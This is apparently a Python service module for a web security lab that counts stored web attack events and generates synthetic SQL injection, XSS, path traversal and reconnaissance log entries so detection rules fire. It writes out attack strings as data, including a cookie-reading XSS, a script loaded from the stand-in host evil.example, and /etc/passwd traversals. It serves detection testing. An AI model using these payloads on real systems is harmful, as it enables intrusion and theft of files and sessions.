"""Web security lab service (Phase 9).

The lab reuses the canonical ingestion pipeline: the "simulate" endpoint builds
raw web-family payloads, normalizes them through ``normalize_to_ingested``, and
stores them with the same dedicated/correlate flow as every other event. The
curated web rules (R0009–R0012) then fire on the attack signatures, so the lab
serves as a live detection demo and a source of realistic web detections.
"""

import uuid
from collections import Counter
from datetime import UTC, datetime, timedelta

from sqlalchemy import func, or_, select
from sqlalchemy.orm import Session

from app.models.detection import DetectionRule, RuleMatch
from app.models.events import SecurityEvent
from app.services.ingestion import ingest_events, normalize_to_ingested

WEB_CATEGORY = "web"
MAX_ROWS_SCANNED = 20000

TECHNIQUES = ("sqli", "xss", "path_traversal", "web_probe")


def _web_query(category: str = WEB_CATEGORY):
    return select(SecurityEvent).where(SecurityEvent.category == category)


def overview(db: Session, window_hours: int = 24) -> dict:
    now = datetime.now(UTC)
    since = now - timedelta(hours=window_hours)

    all_time = (
        db.scalar(
            select(func.count())
            .select_from(SecurityEvent)
            .where(SecurityEvent.category == WEB_CATEGORY)
        )
        or 0
    )
    rows = db.scalars(
        _web_query()
        .where(SecurityEvent.timestamp >= since)
        .order_by(SecurityEvent.timestamp.desc())
        .limit(MAX_ROWS_SCANNED)
    ).all()

    severities: Counter[str] = Counter()
    techniques: Counter[str] = Counter()
    event_types: Counter[str] = Counter()
    for row in rows:
        severities[row.severity] += 1
        techniques[row.mitre_technique or "unmapped"] += 1
        event_types[row.event_type or "web_request"] += 1

    detections = db.execute(
        select(DetectionRule.rule_id, DetectionRule.name, func.count(RuleMatch.id))
        .join(RuleMatch, RuleMatch.rule_id == DetectionRule.id)
        .where(DetectionRule.category == WEB_CATEGORY, RuleMatch.last_seen >= since)
        .group_by(DetectionRule.rule_id, DetectionRule.name)
    ).all()

    return {
        "generated_at": now.isoformat(),
        "window_hours": window_hours,
        "attacks_total": len(rows),
        "attacks_all_time": all_time,
        "severity_counts": [
            {"severity": name, "count": count} for name, count in severities.most_common()
        ],
        "technique_counts": [
            {"technique": name, "count": count} for name, count in techniques.most_common()
        ],
        "event_type_counts": [
            {"event_type": name, "count": count} for name, count in event_types.most_common()
        ],
        "detections": [
            {"rule_id": rule, "rule_name": name, "count": count} for rule, name, count in detections
        ],
    }


def attacks(
    db: Session,
    *,
    severity: str | None,
    technique: str | None,
    q: str | None,
    page: int,
    page_size: int,
) -> tuple[list[SecurityEvent], int]:
    base = select(SecurityEvent).where(SecurityEvent.category == WEB_CATEGORY)
    if severity:
        base = base.where(SecurityEvent.severity == severity)
    if technique:
        base = base.where(SecurityEvent.mitre_technique == technique)
    if q:
        like = f"%{q}%"
        base = base.where(
            or_(
                SecurityEvent.url.ilike(like),
                SecurityEvent.raw_message.ilike(like),
                SecurityEvent.source_ip.ilike(like),
            )
        )

    total = db.scalar(select(func.count()).select_from(base.subquery())) or 0
    rows = db.scalars(
        base.order_by(SecurityEvent.timestamp.desc(), SecurityEvent.id.desc())
        .offset((page - 1) * page_size)
        .limit(page_size)
    ).all()
    return list(rows), total


def simulate_attack(
    db: Session,
    technique: str,
    *,
    target_url: str | None = None,
    source_ip: str | None = None,
) -> tuple[list[SecurityEvent], int]:
    """Generate one warm-up request plus attack requests for the technique.

    Returns (created_events, duplicate_count). Events flow through the same
    normalize/store path as the bulk ingestion API, so detection runs.
    """
    if technique not in TECHNIQUES:
        raise ValueError(f"unsupported technique {technique!r}")

    origin = source_ip or "198.51.100.23"
    host = target_url or "http://lab.hacks.local/app"
    stamp = uuid.uuid4().hex[:10]

    warm_up = {
        "family": "web",
        "event_id": f"wrx-{stamp}-warm",
        "source_ip": origin,
        "hostname": "lab-web-01",
        "url": f"{host}/",
        "event_type": "web_request",
        "status": 200,
        "method": "GET",
        "severity": "info",
        "raw_message": f"GET {host}/ -> 200 (warm-up request)",
    }
    payloads = [warm_up] + _attack_payloads(technique, origin, host, stamp)
    events = [normalize_to_ingested(payload) for payload in payloads]

    created, duplicates = ingest_events(db, events)
    # Drop the warm-up request; surface only the attack requests.
    return created[1:], duplicates


def _attack_payloads(technique: str, origin: str, host: str, stamp: str) -> list[dict]:
    base = {
        "family": "web",
        "source_ip": origin,
        "hostname": "lab-web-01",
        "event_type": "web_request",
        "method": "GET",
    }
    if technique == "sqli":
        return [
            {
                **base,
                "event_id": f"wrx-{stamp}-sqli-1",
                "url": f"{host}/search?q=' or 1=1--",
                "status": 500,
                "severity": "high",
                "mitre_technique": "T1190",
                "mitre_tactic": "TA0001",
                "raw_message": "SQLi tainted parameter search:q -> SQL error echoed",
            },
            {
                **base,
                "event_id": f"wrx-{stamp}-sqli-2",
                "url": f"{host}/products?id=1 OR 1=1",
                "status": 200,
                "severity": "high",
                "mitre_technique": "T1190",
                "mitre_tactic": "TA0001",
                "raw_message": "SQLi boolean payload -> all rows returned",
            },
        ]
    if technique == "xss":
        return [
            {
                **base,
                "event_id": f"wrx-{stamp}-xss-1",
                "url": f"{host}/comment?text=<script>alert(document.cookie)</script>",
                "status": 200,
                "severity": "medium",
                "mitre_technique": "T1059.007",
                "mitre_tactic": "TA0002",
                "raw_message": "Reflected XSS probe reflected unescaped in response",
            },
            {
                **base,
                "event_id": f"wrx-{stamp}-xss-2",
                "url": f"{host}/search?q=<script src=//evil.example></script>",
                "status": 200,
                "severity": "medium",
                "mitre_technique": "T1059.007",
                "mitre_tactic": "TA0002",
                "raw_message": "XSS with remote script source",
            },
        ]
    if technique == "path_traversal":
        return [
            {
                **base,
                "event_id": f"wrx-{stamp}-pt-1",
                "url": f"{host}/../../../../etc/passwd",
                "status": 200,
                "severity": "high",
                "mitre_technique": "T1083",
                "mitre_tactic": "TA0007",
                "raw_message": "Unencoded traversal -> /etc/passwd readable",
            },
            {
                **base,
                "event_id": f"wrx-{stamp}-pt-2",
                "url": f"{host}/download?file=..%2f..%2f..%2fetc%2fpasswd",
                "status": 200,
                "severity": "high",
                "mitre_technique": "T1083",
                "mitre_tactic": "TA0007",
                "raw_message": "Encoded traversal ..%2f bypasses naive filters",
            },
        ]
    # web_probe
    return [
        {
            **base,
            "event_type": "web_probe",
            "event_id": f"wrx-{stamp}-probe-{index}",
            "url": path,
            "status": 404,
            "severity": "medium",
            "mitre_technique": "T1595",
            "mitre_tactic": "TA0043",
            "raw_message": f"Probe {path} -> 404 (reconnaissance sweep)",
        }
        for index, path in enumerate(
            (
                "/admin",
                "/backup.zip",
                "/.git/config",
                "/wp-login.php",
                "/server-status",
                "/phpinfo.php",
            ),
            start=1,
        )
    ]
